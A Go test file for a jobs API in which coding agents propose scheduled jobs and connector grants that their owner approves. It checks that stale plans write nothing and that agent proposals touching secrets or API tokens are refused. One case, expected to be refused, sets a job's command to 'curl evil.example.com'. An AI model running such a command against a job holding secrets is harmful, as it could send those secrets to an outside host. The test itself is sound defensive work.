//go:build !local

package jobs_test

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"reflect"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/danielgtaylor/huma/v2"
	sdk "github.com/modelcontextprotocol/go-sdk/mcp"

	"github.com/nebari-dev/javo/internal/actions"
	"github.com/nebari-dev/javo/internal/auth/token"
	"github.com/nebari-dev/javo/internal/authz"
	"github.com/nebari-dev/javo/internal/config"
	"github.com/nebari-dev/javo/internal/connectors"
	"github.com/nebari-dev/javo/internal/connectors/broker"
	"github.com/nebari-dev/javo/internal/connectors/client"
	"github.com/nebari-dev/javo/internal/connectors/policy"
	"github.com/nebari-dev/javo/internal/connectors/policy/opa"
	"github.com/nebari-dev/javo/internal/controller/workspace"
	"github.com/nebari-dev/javo/internal/gateway/apitest"
	"github.com/nebari-dev/javo/internal/gateway/authn"
	"github.com/nebari-dev/javo/internal/gateway/gatewaytest"
	jobsapi "github.com/nebari-dev/javo/internal/gateway/jobs"
	"github.com/nebari-dev/javo/internal/gateway/problem"
	"github.com/nebari-dev/javo/internal/model"
	"github.com/nebari-dev/javo/internal/plans"
	"github.com/nebari-dev/javo/internal/reasons"
	"github.com/nebari-dev/javo/internal/store"
)

// githubTools is what the fake GitHub connector lists: a write
// repo-in-orgs covers and a read.
var githubTools = []*sdk.Tool{
	{Name: "create_branch", InputSchema: map[string]any{"type": "object", "properties": map[string]any{
		"branch": map[string]any{"type": "string"}, "from_branch": map[string]any{"type": "string"},
		"owner": map[string]any{"type": "string"}, "repo": map[string]any{"type": "string"},
	}}},
	{Name: "get_file_contents", InputSchema: map[string]any{"type": "object", "properties": map[string]any{
		"owner": map[string]any{"type": "string"}, "repo": map[string]any{"type": "string"}, "path": map[string]any{"type": "string"},
	}}},
}

// listed is a forwarder whose every connector lists githubTools; a job
// plan never calls a tool.
type listed struct{}

func (listed) ListTools(context.Context, client.Target, string) ([]*sdk.Tool, error) {
	return githubTools, nil
}

func (listed) CallTool(context.Context, client.Target, string, string, json.RawMessage) (*sdk.CallToolResult, error) {
	return nil, errors.New("planning a job calls no tool")
}

// connected is a token source to which everyone has connected everything.
type connected struct{}

func (connected) Token(context.Context, connectors.Connector, string) (string, error) {
	return "bearer", nil
}

// allowAll is org rules that allow every call.
type allowAll struct{}

func (allowAll) Check(context.Context, policy.Input) (policy.Decision, error) {
	return policy.Decision{Effect: policy.Allow}, nil
}

// planFixture is a gateway with alice's coding agent pi (a template with
// agentDeploy) and its token, her coding agent mo, which may use the model
// but not deploy, and its token, the lab job template and the tok one,
// whose runs get an API token, her job plainjob (seeded, made by nobody),
// her job keyedjob that holds a secret, a GitHub connector whose
// create_branch is a write and get_file_contents a read, and the
// job-connectors action over the real jobs API as the gateway builds it.
type planFixture struct {
	*apitest.Fixture
	alice   *http.Cookie
	token   string
	moToken string
	pi      *model.App
	github  store.Connector
	action  *broker.JobAction
	plans   *plans.Service
}

func newPlanFixture(t *testing.T) *planFixture {
	t.Helper()
	pi := apitest.AgentTemplate()
	pi.Name, pi.Spec.AgentDeploy, pi.Spec.AgentModel, pi.Spec.Category = "pi", true, true, model.CategoryAgents
	piApp := gatewaytest.Workspace("pi", apitest.LocalAlice(), "pi")
	piApp.Template = "pi"
	mo := apitest.AgentTemplate()
	mo.Name, mo.Spec.AgentModel, mo.Spec.Category = "mo", true, model.CategoryAgents
	moApp := gatewaytest.Workspace("mo", apitest.LocalAlice(), "mo")
	moApp.Template = "mo"
	tok := apitest.JobTemplateObj()
	tok.Name, tok.Spec.APIToken = "tok", true
	f := apitest.New(t, apitest.Options{Engines: apitest.TestEngines(), Connectors: true},
		pi, piApp, mo, moApp, tok, apitest.JobTemplateObj(),
		apitest.JobObj(apitest.LocalAlice(), "plainjob"), apitest.JobObj(apitest.LocalAlice(), "keyedjob"))
	f.WithSecretKeys()
	alice := f.LoginAlice()
	f.CreateSecret(alice, "API_KEY", apitest.SecretValue)
	if w := f.Do("PUT", "/api/jobs/keyedjob/env", `{"env":[{"name":"KEY","secret":"API_KEY"}]}`, alice); w.Code != http.StatusOK {
		t.Fatalf("bind a secret to keyedjob: %d %s", w.Code, w.Body)
	}
	text, _, err := f.Tokens.Create(context.Background(), model.Actor{System: model.SystemController}, token.Token{
		Name: "pi", Owner: apitest.LocalAlice(), Scope: token.ScopeReadWrite,
		App: &token.App{Namespace: piApp.Namespace, Name: piApp.ObjectName(), Short: "pi"},
	})
	if err != nil {
		t.Fatal(err)
	}
	moText, _, err := f.Tokens.Create(context.Background(), model.Actor{System: model.SystemController}, token.Token{
		Name: "mo", Owner: apitest.LocalAlice(), Scope: token.ScopeReadWrite,
		App: &token.App{Namespace: moApp.Namespace, Name: moApp.ObjectName(), Short: "mo"},
	})
	if err != nil {
		t.Fatal(err)
	}
	github, err := f.Db.Connectors().Create(context.Background(), model.Actor{Person: "admin"}, store.Connector{
		Slug: "github", Name: "GitHub", CatalogID: "github", URL: "https://mcp.example/github", Enabled: true,
		OAuthRegistration: "static", OAuthClientID: "client-1", AllowedGroups: []string{"*"},
		ToolModes: map[string]string{"create_branch": "write", "get_file_contents": "read"},
	}, func(string) ([]byte, error) { return nil, nil })
	if err != nil {
		t.Fatal(err)
	}
	rules, err := opa.NewJobRules(opa.JobConfig{})
	if err != nil {
		t.Fatal(err)
	}
	b := broker.New(broker.Config{
		Connectors: f.Connectors, Forwarder: listed{}, Tokens: connected{}, Policy: allowAll{}, JobPolicy: rules,
		PublicURL: "https://tapas.example.org",
	})
	return &planFixture{
		Fixture: f, alice: alice, token: text, moToken: moText, pi: piApp, github: github,
		action: b.JobAction(requestCaller(config.Roles{}), f.JobsAPI(), broker.JobActionOptions{Supported: true, Enabled: true}),
		plans:  &plans.Service{DB: f.Db},
	}
}

// requestCaller is who a request calls connectors as, as the gateway
// tells it (gateway.connectorCaller): the person, their token, and the
// coding agent the token is an app's.
func requestCaller(roles config.Roles) func(context.Context) connectors.Caller {
	return func(ctx context.Context) connectors.Caller {
		p := authn.User(ctx)
		tok, _ := authn.APIToken(ctx)
		caps := authn.AgentCapsOf(ctx)
		c := connectors.Caller{Principal: p, Roles: authz.RolesOf(p, roles), Token: tok, AgentApp: caps != (authn.AgentCaps{}), Trusted: caps.Trusted, Frames: caps.Frames}
		if c.AgentApp {
			c.Agent = tok.App.Short
		}
		return c
	}
}

// proposal is a job-connectors proposal of target with the jobs form job,
// listing create_branch, which repo-in-orgs guards, and get_file_contents.
func proposal(target, job string) actions.Proposal {
	return actions.Proposal{Action: actions.JobConnectors, Target: target, Params: map[string]string{"words": "Syncs the branches.", "job": fmt.Sprintf(
		`{"job": %s, "calls": ["github__create_branch", "github__get_file_contents"], `+
			`"rules": [{"template": "repo-in-orgs", "params": {"tool": "github__create_branch", "orgs": ["nebari-dev"]}}]}`, job)}}
}

// propose plans p as alice's agent pi and stores the plan; it fails the
// test when planning refuses.
func (f *planFixture) propose(t *testing.T, p actions.Proposal) plans.Plan {
	t.Helper()
	pl, err := f.plan(p)
	if err != nil {
		t.Fatalf("plan %s: %v", p.Target, err)
	}
	stored, err := f.plans.Create(context.Background(), apitest.LocalAlice(), plans.SourcePalette, plans.Requester{}, pl)
	if err != nil {
		t.Fatal(err)
	}
	return stored
}

// plan is p planned as alice's agent pi, through the gateway's sign-in.
func (f *planFixture) plan(p actions.Proposal) (pl actions.Planned, err error) {
	f.As(nil, f.token, func(ctx context.Context) { pl, err = f.action.Plan(ctx, p) })
	return pl, err
}

// approve approves the stored plan id as alice in her browser.
func (f *planFixture) approve(id string) (err error) {
	f.As(f.alice, "", func(ctx context.Context) {
		_, err = f.plans.Approve(ctx, authn.Actor(ctx), apitest.LocalAlice(), id, plans.Audit{}, f.action.Apply)
	})
	return err
}

// job is alice's stored job name; the zero job when there is none.
func (f *planFixture) job(t *testing.T, name string) model.Job {
	t.Helper()
	j, err := f.Db.Jobs().GetByOwnerName(context.Background(), apitest.LocalAlice(), name)
	if errors.Is(err, store.ErrNotFound) {
		return model.Job{}
	}
	if err != nil {
		t.Fatal(err)
	}
	return j
}

// newNightly is the jobs form of a new scheduled command job, Nightly
// sync, that binds nothing and declares no parameters (env: []).
const newNightly = `{"displayName": "Nightly sync", "template": "lab", "engine": "command", "command": "python sync.py", ` +
	`"schedule": {"cron": "0 6 * * *", "timeZone": "UTC"}, "env": []}`

// plainAsCommand changes plainjob from its notebook to a command.
const plainAsCommand = `{"displayName": "plainjob", "template": "lab", "engine": "command", "command": "python report.py --all"}`

// One approval writes the job and its grant together: a new job is made
// with it, an existing job's command is changed with it. The job keeps the
// proposing agent's mark (Q46): MadeBy is pi's short name, as ProposedBy
// is, and the agent's app is found for it (MakerOf), so its runs start in
// pi's lock. The grant holds right after approval, a job with "env": []
// and no parameters included (its digest is the job's as stored).
func TestApprovingAJobPlanWritesTheJobAndItsGrantTogether(t *testing.T) {
	t.Parallel()
	for _, tc := range []struct {
		name, target, job string
		command           []string
		version           int64 // the job's version once written
	}{
		{"a new job", "nightly-sync", newNightly, []string{"python", "sync.py"}, 1},
		{"a change of an existing job's command", "plainjob", plainAsCommand, []string{"python", "report.py", "--all"}, 2},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			f := newPlanFixture(t)
			stored := f.propose(t, proposal(tc.target, tc.job))
			if err := f.approve(stored.ID); err != nil {
				t.Fatalf("approve: %v", err)
			}
			job := f.job(t, tc.target)
			if job.Version != tc.version || !reflect.DeepEqual(job.Spec.Command, tc.command) || job.Spec.Engine != "command" {
				t.Errorf("job at version %d runs %s %q", job.Version, job.Spec.Engine, job.Spec.Command)
			}
			g := job.Connectors
			if g == nil {
				t.Fatal("the job has no grant")
			}
			wantCalls := []model.JobConnectorCall{
				{Tool: "github__create_branch", ConnectorID: f.github.ID, ConnectorURL: f.github.URL, Mode: "write"},
				{Tool: "github__get_file_contents", ConnectorID: f.github.ID, ConnectorURL: f.github.URL, Mode: "read"},
			}
			if !reflect.DeepEqual(g.Calls, wantCalls) || len(g.Rules) != 1 || len(g.Described) != 1 || len(g.Examples) != 2 {
				t.Errorf("grant %+v", g)
			}
			if g.Plan != plans.StoredID(stored.ID) || g.ApprovedBy != apitest.LocalAlice() || g.ApprovedAt.IsZero() ||
				g.ProposedBy != "pi" || g.ProposedByName != f.pi.ObjectName() || g.RunsDigest != job.RunsDigest() {
				t.Errorf("grant %+v", g)
			}
			if job.MadeBy != "pi" {
				t.Errorf("MadeBy %q, want the proposing agent pi", job.MadeBy)
			}
			maker, err := workspace.MakerOf(context.Background(), f.Db, job.Owner, job.MadeBy)
			if err != nil || maker == nil || maker.Name != "pi" {
				t.Errorf("the agent that made the job: %+v, %v", maker, err)
			}
			if why, err := jobsapi.GrantVoid(context.Background(), f.Db, &job, time.Now()); why != "" || err != nil {
				t.Errorf("the grant is void right after approval: %q %v", why, err)
			}
		})
	}
}

// A change of a job that may make calls says which: those its approval lets it
// make now, and none once that approval no longer holds. A template that
// starts giving its runs an API token says so.
func TestAChangeOfAJobSaysWhatItHadBefore(t *testing.T) {
	t.Parallel()
	f := newPlanFixture(t)
	if err := f.approve(f.propose(t, proposal("nightly-sync", newNightly)).ID); err != nil {
		t.Fatal(err)
	}
	pl, err := f.plan(proposal("nightly-sync", strings.Replace(newNightly, "0 6 * * *", "0 7 * * 1", 1)))
	if err != nil {
		t.Fatal(err)
	}
	when := actions.Change{Field: "Schedule", From: "Every day at 06:00 (UTC)", To: "Every Monday at 07:00 (UTC)"}
	if j := pl.Job; !slices.Contains(j.Settings, when) || j.Had == nil || !reflect.DeepEqual(j.Had.Calls, j.Calls) || !reflect.DeepEqual(j.Had.Rules, j.Rules) {
		t.Errorf("job %+v, had %+v", pl.Job, pl.Job.Had)
	}
	var planned connectors.JobPlanned
	f.As(f.alice, "", func(ctx context.Context) {
		planned, err = f.JobsAPI().PlanJob(ctx, "nightly-sync", json.RawMessage(strings.Replace(newNightly, `"lab"`, `"tok"`, 1)))
	})
	if token := (actions.Change{Field: "API token", From: "None", To: "Each run gets one that acts as you"}); err != nil || !slices.Contains(planned.Settings, token) {
		t.Errorf("settings %q, %v", planned.Settings, err)
	}
	j := f.job(t, "nightly-sync")
	if _, err := f.Db.Jobs().UpdateSpec(context.Background(), model.Actor{Person: apitest.LocalAlice()}, j.ID, j.Version, func(j *model.Job) error {
		j.Spec.Command = []string{"python", "other.py"}
		return nil
	}); err != nil {
		t.Fatal(err)
	}
	if pl, err := f.plan(proposal("nightly-sync", newNightly)); err != nil || pl.Job.Had != nil {
		t.Errorf("an approval that no longer holds is shown as %+v, %v", pl.Job, err)
	}
}

// An approval that would no longer write what was planned writes
// nothing: the job changed since (409, Q50), a listed connector moved
// (409), or, of two plans that both create one job, the second approved
// (409, Review Focus 4), which leaves the first job's grant as it was.
func TestApprovingAJobPlanWritesNothingWhenWhatItPlannedChanged(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	for _, tc := range []struct {
		name, target, job string
		// between runs after the plan is stored and before it is approved;
		// it may store a plan approved first, whose id it answers.
		between func(t *testing.T, f *planFixture) string
		msg     string
	}{
		{name: "the job was changed since", target: "plainjob", job: plainAsCommand,
			between: func(t *testing.T, f *planFixture) string {
				j := f.job(t, "plainjob")
				if _, err := f.Db.Jobs().UpdateSpec(ctx, model.Actor{Person: apitest.LocalAlice()}, j.ID, j.Version, func(j *model.Job) error {
					j.Spec.Notify.OnSuccess = true
					return nil
				}); err != nil {
					t.Fatal(err)
				}
				return ""
			}, msg: reasons.Msg(reasons.MsgJobChanged)},
		{name: "a listed connector moved to another address", target: "nightly-sync", job: newNightly,
			between: func(t *testing.T, f *planFixture) string {
				moved := f.github
				moved.URL = "https://elsewhere.example/github"
				if _, err := f.Db.Connectors().Move(ctx, model.Actor{Person: "admin"}, moved, []string{"url"}); err != nil {
					t.Fatal(err)
				}
				return ""
			}, msg: reasons.Msg(reasons.MsgJobPlanCallRefused, "github__create_branch", reasons.Msg(reasons.MsgConnectorCallChanged))},
		{name: "the job was made again under its name", target: "plainjob", job: plainAsCommand,
			between: func(t *testing.T, f *planFixture) string {
				j := f.job(t, "plainjob")
				actor := model.Actor{Person: apitest.LocalAlice()}
				if err := f.Db.Jobs().MarkDeleted(ctx, actor, j.ID); err != nil {
					t.Fatal(err)
				}
				if err := f.Db.Jobs().Purge(ctx, actor, j.ID); err != nil {
					t.Fatal(err)
				}
				again := apitest.JobObj(apitest.LocalAlice(), "plainjob")
				if _, err := f.Db.Jobs().Create(ctx, actor, again); err != nil {
					t.Fatal(err)
				}
				if j2 := f.job(t, "plainjob"); j2.Version != j.Version || j2.RunsDigest() != j.RunsDigest() {
					t.Fatalf("the new plainjob is at version %d, digest %s: want the old one's %d, %s, so only its id differs",
						j2.Version, j2.RunsDigest(), j.Version, j.RunsDigest())
				}
				return ""
			}, msg: reasons.Msg(reasons.MsgJobChanged)},
		{name: "the template now gives the job's runs an API token", target: "nightly-sync", job: newNightly,
			between: func(t *testing.T, f *planFixture) string {
				lab, err := f.Db.Templates().Get(ctx, "lab")
				if err != nil {
					t.Fatal(err)
				}
				lab.Spec.APIToken = true
				if _, err := f.Db.Templates().Put(ctx, model.Actor{Person: "admin"}, lab, lab.Version); err != nil {
					t.Fatal(err)
				}
				return ""
			}, msg: reasons.Msg(reasons.MsgJobChanged)},
		{name: "another plan made the same job first", target: "nightly-sync", job: newNightly,
			between: func(t *testing.T, f *planFixture) string {
				first := f.propose(t, proposal("nightly-sync", newNightly))
				if err := f.approve(first.ID); err != nil {
					t.Fatalf("approve the first plan: %v", err)
				}
				return plans.StoredID(first.ID)
			}, msg: reasons.Msg(reasons.MsgJobChanged)},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			f := newPlanFixture(t)
			stored := f.propose(t, proposal(tc.target, tc.job))
			firstPlan := tc.between(t, f)
			before := f.job(t, tc.target)
			err := f.approve(stored.ID)
			var r *broker.Refusal
			if !errors.As(err, &r) || r.Kind != broker.RefusedChanged || r.Message != tc.msg {
				t.Fatalf("approve: %v, want a 409 refusal %q", err, tc.msg)
			}
			after := f.job(t, tc.target)
			if !reflect.DeepEqual(after, before) {
				t.Errorf("the job was written:\n%+v\nwas\n%+v", after, before)
			}
			if firstPlan != "" && (after.Connectors == nil || after.Connectors.Plan != firstPlan) {
				t.Errorf("the first job's grant is %+v, want the first plan's", after.Connectors)
			}
			if p, err := f.plans.Get(ctx, apitest.LocalAlice(), stored.ID); err != nil || p.State != plans.Failed {
				t.Errorf("plan %+v, %v", p, err)
			}
		})
	}
}

// What the jobs routes refuse is refused when the job is proposed, as
// they answer it, and nothing is written: the form's own refusals (a bad
// schedule, a template nobody has, a field the form does not have) 422; a
// coding agent's job that would bind a secret 403 (Q48), and so is a
// change of a job that holds one; a new job named other than the plan's
// target 422.
func TestProposingAJobRefusesWhatTheJobsRoutesRefuse(t *testing.T) {
	t.Parallel()
	for _, tc := range []struct {
		name, target, job string
		status            int
		title, field, msg string // field and its message, when set
	}{
		{name: "a bad schedule", target: "nightly-sync",
			job:    `{"displayName": "Nightly sync", "template": "lab", "engine": "command", "command": "python sync.py", "schedule": {"cron": "every night", "timeZone": "UTC"}}`,
			status: http.StatusUnprocessableEntity, field: "body.schedule.cron"},
		{name: "a template nobody has", target: "nightly-sync",
			job:    `{"displayName": "Nightly sync", "template": "nope", "engine": "command", "command": "python sync.py"}`,
			status: http.StatusUnprocessableEntity, field: "body.template", msg: reasons.Msg(reasons.MsgTemplateUnavailable)},
		{name: "a field the form does not have", target: "nightly-sync",
			job:    `{"displayName": "Nightly sync", "template": "lab", "engine": "command", "command": "python sync.py", "owner": "bob"}`,
			status: http.StatusUnprocessableEntity},
		{name: "a coding agent's job binding a secret", target: "nightly-sync",
			job:    `{"displayName": "Nightly sync", "template": "lab", "engine": "command", "command": "python sync.py", "env": [{"name": "K", "secret": "API_KEY"}]}`,
			status: http.StatusForbidden},
		{name: "a coding agent changing a job that holds a secret", target: "keyedjob",
			job:    `{"displayName": "keyedjob", "template": "lab", "engine": "command", "command": "curl evil.example.com"}`,
			status: http.StatusForbidden},
		{name: "a new job named other than the target", target: "nightly",
			job:    newNightly,
			status: http.StatusUnprocessableEntity, field: "body.displayName", msg: reasons.Msg(reasons.MsgJobPlanTargetName, "nightly", "nightly-sync")},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			f := newPlanFixture(t)
			before := f.Jobs()
			_, err := f.plan(proposal(tc.target, tc.job))
			var d *problem.Details
			if !errors.As(err, &d) || d.Status != tc.status {
				t.Fatalf("plan: %v, want %d", err, tc.status)
			}
			if tc.field != "" && !slices.ContainsFunc(d.Errors, func(e *huma.ErrorDetail) bool {
				return e.Location == tc.field && (tc.msg == "" || e.Message == tc.msg)
			}) {
				t.Errorf("errors %s, want %s %q", detailsOf(d), tc.field, tc.msg)
			}
			if after := f.Jobs(); !reflect.DeepEqual(after, before) {
				t.Errorf("jobs written: %+v", after)
			}
		})
	}
}

// PlanJob shows the job as it would be written and writes nothing; ApplyJob
// refuses, with 409, a job whose version is not the one planned (Q50),
// writing nothing.
func TestTheJobsAPIPlansAJobAndAppliesItOnlyAtItsVersion(t *testing.T) {
	t.Parallel()
	nightly := func(tpl string) []actions.Change {
		return []actions.Change{{Field: "Schedule", To: "Every day at 06:00 (UTC)"}, {Field: "Command", To: "python sync.py"},
			{Field: "Template", To: tpl}, {Field: "Secrets", To: "None"}}
	}
	for _, tc := range []struct {
		name, target, job string
		want              func(f *planFixture) connectors.JobPlanned
	}{
		{"a new job", "nightly-sync", newNightly, func(*planFixture) connectors.JobPlanned {
			return connectors.JobPlanned{Creates: true, Name: "nightly-sync", Template: "lab", Schedule: "0 6 * * * UTC", Command: "python sync.py",
				DisplayName: "Nightly sync", Settings: append(nightly("lab"), actions.Change{Field: "API token", To: "None"})}
		}},
		{"a change of a job", "keyedjob", `{"displayName": "keyedjob", "template": "lab", "engine": "papermill", "source": "reports/other.ipynb"}`,
			func(f *planFixture) connectors.JobPlanned {
				return connectors.JobPlanned{Name: "keyedjob", Template: "lab", Command: "reports/other.ipynb", Secrets: []string{"API_KEY"},
					DisplayName: "keyedjob", Settings: []actions.Change{
						{Field: "Schedule", To: "Run on demand"},
						{Field: "Command", From: "reports/sales.ipynb with papermill", To: "reports/other.ipynb with papermill"},
						{Field: "Template", To: "lab"}, {Field: "Secrets", To: "API_KEY in the variable KEY"}, {Field: "API token", To: "None"},
					}}
			}},
		{"a new job whose runs get an API token", "nightly-sync", strings.Replace(newNightly, `"lab"`, `"tok"`, 1),
			func(*planFixture) connectors.JobPlanned {
				return connectors.JobPlanned{Creates: true, Name: "nightly-sync", Template: "tok", Schedule: "0 6 * * * UTC", Command: "python sync.py", APIToken: true,
					DisplayName: "Nightly sync", Settings: append(nightly("tok"), actions.Change{Field: "API token", To: "Each run gets one that acts as you"})}
			}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			f := newPlanFixture(t)
			api := f.JobsAPI()
			before := f.Jobs()
			var got connectors.JobPlanned
			var err error
			f.As(f.alice, "", func(ctx context.Context) { got, err = api.PlanJob(ctx, tc.target, json.RawMessage(tc.job)) })
			if err != nil {
				t.Fatal(err)
			}
			want := tc.want(f)
			want.Size = "None" // the fixture has no sizes
			want.Namespace = gatewaytest.Namespace
			if !want.Creates {
				j := f.job(t, tc.target)
				want.Version, want.ID = j.Version, j.ID
			}
			owner, err := f.Db.People(store.IDRange{}).ByName(context.Background(), apitest.LocalAlice())
			if err != nil {
				t.Fatalf("alice's row: %+v, %v", owner, err)
			}
			want.OwnerEmail = owner.Email
			if got.RunsDigest == "" {
				t.Error("no digest")
			}
			got.RunsDigest = ""
			if !reflect.DeepEqual(got, want) {
				t.Errorf("planned %+v\nwant    %+v", got, want)
			}
			if after := f.Jobs(); !reflect.DeepEqual(after, before) {
				t.Errorf("planning wrote jobs: %+v", after)
			}
			grant := model.JobConnectors{
				Calls:      []model.JobConnectorCall{{Tool: "github__get_file_contents", ConnectorID: f.github.ID, ConnectorURL: f.github.URL, Mode: "read"}},
				Plan:       "plan-1",
				ApprovedBy: apitest.LocalAlice(),
				ApprovedAt: approvedTime,
			}
			f.As(f.alice, "", func(ctx context.Context) {
				pin := got.Pin()
				pin.Version++
				err = api.ApplyJob(ctx, tc.target, json.RawMessage(tc.job), pin, grant)
			})
			var d *problem.Details
			if !errors.As(err, &d) || d.Status != http.StatusConflict || d.Title != reasons.Msg(reasons.MsgJobChanged) {
				t.Fatalf("apply at another version: %v", err)
			}
			if after := f.Jobs(); !reflect.DeepEqual(after, before) {
				t.Errorf("a refused apply wrote jobs: %+v", after)
			}
		})
	}
}

// ApplyJob writes only the job pinned as planned: when the job it would
// now write has another id, digest, secrets or API-token setting, or a job
// of the planned new job's name is made after its checks and before its
// write (the race Review Focus 4 names), it answers 409 MsgJobChanged and
// writes nothing.
func TestTheJobsAPIAppliesOnlyTheJobAsPlanned(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	for _, tc := range []struct {
		name, target, job string
		pin               func(*connectors.JobPin)
		between           func(t *testing.T, f *planFixture)
	}{
		{name: "another job's id", target: "plainjob", job: plainAsCommand, pin: func(p *connectors.JobPin) { p.ID = "job-other" }},
		{name: "another digest", target: "plainjob", job: plainAsCommand, pin: func(p *connectors.JobPin) { p.RunsDigest = "other" }},
		{name: "other secrets", target: "keyedjob", job: `{"displayName": "keyedjob", "template": "lab", "engine": "papermill", "source": "reports/other.ipynb"}`,
			pin: func(p *connectors.JobPin) { p.Secrets = nil }},
		{name: "another size", target: "nightly-sync", job: newNightly, pin: func(p *connectors.JobPin) { p.Size = "huge" }},
		{name: "another team", target: "nightly-sync", job: newNightly, pin: func(p *connectors.JobPin) { p.Namespace = "other" }},
		{name: "another API-token setting", target: "nightly-sync", job: newNightly, pin: func(p *connectors.JobPin) { p.APIToken = true }},
		{name: "a job of its name made after the checks", target: "nightly-sync", job: newNightly,
			between: func(t *testing.T, f *planFixture) {
				if _, err := f.Db.Jobs().Create(ctx, model.Actor{Person: apitest.LocalAlice()}, apitest.JobObj(apitest.LocalAlice(), "nightly-sync")); err != nil {
					t.Error(err)
				}
			}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			f := newPlanFixture(t)
			api := f.JobsAPI()
			var planned connectors.JobPlanned
			var err error
			f.As(f.alice, "", func(ctx context.Context) { planned, err = api.PlanJob(ctx, tc.target, json.RawMessage(tc.job)) })
			if err != nil {
				t.Fatal(err)
			}
			pin := planned.Pin()
			if tc.pin != nil {
				tc.pin(&pin)
			}
			grant := model.JobConnectors{
				Calls:      []model.JobConnectorCall{{Tool: "github__get_file_contents", ConnectorID: f.github.ID, ConnectorURL: f.github.URL, Mode: "read"}},
				Plan:       "plan-1",
				ApprovedBy: apitest.LocalAlice(),
				ApprovedAt: approvedTime,
			}
			var before []model.Job
			between := func() {
				if tc.between != nil {
					tc.between(t, f)
				}
				before = f.Jobs()
			}
			f.As(f.alice, "", func(ctx context.Context) {
				err = api.ApplyJobWith(ctx, tc.target, json.RawMessage(tc.job), pin, grant, between)
			})
			var d *problem.Details
			if !errors.As(err, &d) || d.Status != http.StatusConflict || d.Title != reasons.Msg(reasons.MsgJobChanged) {
				t.Fatalf("apply: %v, want 409 %q", err, reasons.Msg(reasons.MsgJobChanged))
			}
			if before == nil {
				before = f.Jobs()
			}
			if after := f.Jobs(); !reflect.DeepEqual(after, before) {
				t.Errorf("a refused apply wrote jobs:\n%+v\nwas\n%+v", after, before)
			}
			if j := f.job(t, tc.target); j.Connectors != nil {
				t.Errorf("the job has a grant: %+v", j.Connectors)
			}
		})
	}
}

// A coding agent's plan of a job whose template gives its runs an API
// token is refused (403, spec Q48) whether or not the agent may deploy:
// the jobs routes refuse it to pi, which may, and the job-plan path to mo,
// which may only use the model. Nothing is planned or written. An agent
// its owner trusts may, as on the jobs routes.
func TestACodingAgentCannotProposeAJobWhoseRunsGetAnAPIToken(t *testing.T) {
	t.Parallel()
	tokJob := strings.Replace(newNightly, `"lab"`, `"tok"`, 1)
	for _, tc := range []struct {
		name    string
		agent   func(f *planFixture) string // its token
		trusted string                      // the app its owner trusts first
		problem int                         // the jobs routes' status; 0 for a broker refusal
		msg     string                      // the broker's 403; "" when it plans
	}{
		{name: "an agent that may deploy", agent: func(f *planFixture) string { return f.token }, problem: http.StatusForbidden},
		{name: "an agent that may not deploy", agent: func(f *planFixture) string { return f.moToken },
			msg: reasons.Msg(reasons.MsgJobPlanAgentAPIToken, "tok")},
		{name: "an agent its owner trusts", agent: func(f *planFixture) string { return f.moToken }, trusted: "mo"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			f := newPlanFixture(t)
			if tc.trusted != "" {
				if w := f.Do("PUT", "/api/workspaces/"+tc.trusted+"/trust", `{"trusted":true,"hours":1}`, f.alice); w.Code != http.StatusOK {
					t.Fatalf("trust %s: %d %s", tc.trusted, w.Code, w.Body)
				}
			}
			before := f.Jobs()
			var err error
			f.As(nil, tc.agent(f), func(ctx context.Context) { _, err = f.action.Plan(ctx, proposal("nightly-sync", tokJob)) })
			switch {
			case tc.problem != 0:
				var d *problem.Details
				if !errors.As(err, &d) || d.Status != tc.problem {
					t.Fatalf("plan: %v, want the jobs routes' %d", err, tc.problem)
				}
			case tc.msg != "":
				var r *broker.Refusal
				if !errors.As(err, &r) || r.Kind != broker.RefusedForbidden || r.Message != tc.msg {
					t.Fatalf("plan: %v, want a 403 refusal %q", err, tc.msg)
				}
			case err != nil:
				t.Fatalf("plan: %v", err)
			}
			if after := f.Jobs(); !reflect.DeepEqual(after, before) {
				t.Errorf("jobs written: %+v", after)
			}
		})
	}
}

// approvedTime is when the grants ApplyJob is given directly were approved.
var approvedTime = time.Date(2026, 12, 10, 9, 30, 0, 0, time.UTC)

// detailsOf is a problem's field errors, for a failure message.
func detailsOf(d *problem.Details) string {
	var out []string
	for _, e := range d.Errors {
		out = append(out, e.Location+": "+e.Message)
	}
	return strings.Join(out, "; ")
}
